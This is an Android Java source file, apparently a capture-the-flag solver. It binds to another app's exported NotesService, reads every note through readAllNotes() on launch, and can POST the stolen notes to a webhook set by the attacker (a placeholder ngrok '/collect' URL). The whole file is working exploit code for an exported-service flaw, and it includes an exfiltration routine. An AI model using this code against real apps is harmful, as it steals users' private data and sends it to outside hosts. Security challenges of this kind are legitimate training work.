package com.lbyte.vault.solver;

import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.ServiceConnection;
import android.os.AsyncTask;
import android.os.Bundle;
import android.os.IBinder;
import android.util.Log;
import android.widget.Button;
import android.widget.TextView;

import androidx.activity.ComponentActivity;

import com.lbyte.vault.aidl.INotesService;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;

public class MainActivity extends ComponentActivity {
    private static final String TAG = "Solver";
    private INotesService svc;
    private TextView out;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);
        out = findViewById(R.id.output);

        Button bindBtn = findViewById(R.id.bindBtn);
        Button dumpBtn = findViewById(R.id.dumpBtn);

        bindBtn.setOnClickListener(v -> bind());
        dumpBtn.setOnClickListener(v -> dump());

        // Auto-bind on launch (dump will happen automatically after connection)
        bind();
    }

    private final ServiceConnection conn = new ServiceConnection() {
        @Override public void onServiceConnected(ComponentName name, IBinder binder) {
            svc = INotesService.Stub.asInterface(binder);
            log("Connected to " + name);
            // Auto-dump notes after successful connection
            dump();
        }
        @Override public void onServiceDisconnected(ComponentName name) {
            svc = null;
            log("Disconnected from " + name);
        }
    };

    private void bind() {
        Intent i = new Intent();
        // Explicitly target the exported service in challenge.apk
        i.setComponent(new ComponentName(
                "com.lbyte.vault",
                "com.lbyte.vault.NotesService"
        ));
        boolean ok = bindService(i, conn, Context.BIND_AUTO_CREATE);
        log("bindService: " + ok);
    }

    private void dump() {
        if (svc == null) {
            log("Service not connected yet.");
            return;
        }
        AsyncTask.execute(() -> {
            try {
                String json = svc.readAllNotes();
                log("readAllNotes():\n" + json);

                // OPTIONAL: exfil to webhook (set your URL here or leave null)
                String webhook = null; // e.g., "https://<your-ngrok>/collect"
                if (webhook != null) {
                    post(webhook, json);
                    log("Exfil sent to: " + webhook);
                }
            } catch (Exception e) {
                log("Error: " + e.getMessage());
                Log.e(TAG, "dump()", e);
            }
        });
    }

    private static void post(String url, String body) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
        c.setRequestMethod("POST");
        c.setDoOutput(true);
        c.setRequestProperty("Content-Type", "application/json");
        try (OutputStream os = c.getOutputStream()) {
            os.write(body.getBytes());
        }
        int code = c.getResponseCode();
        c.disconnect();
        if (code < 200 || code >= 300) {
            throw new RuntimeException("POST failed: " + code);
        }
    }

    private void log(String s) {
        runOnUiThread(() -> out.append(s + "\n"));
        Log.i(TAG, s);
    }
}
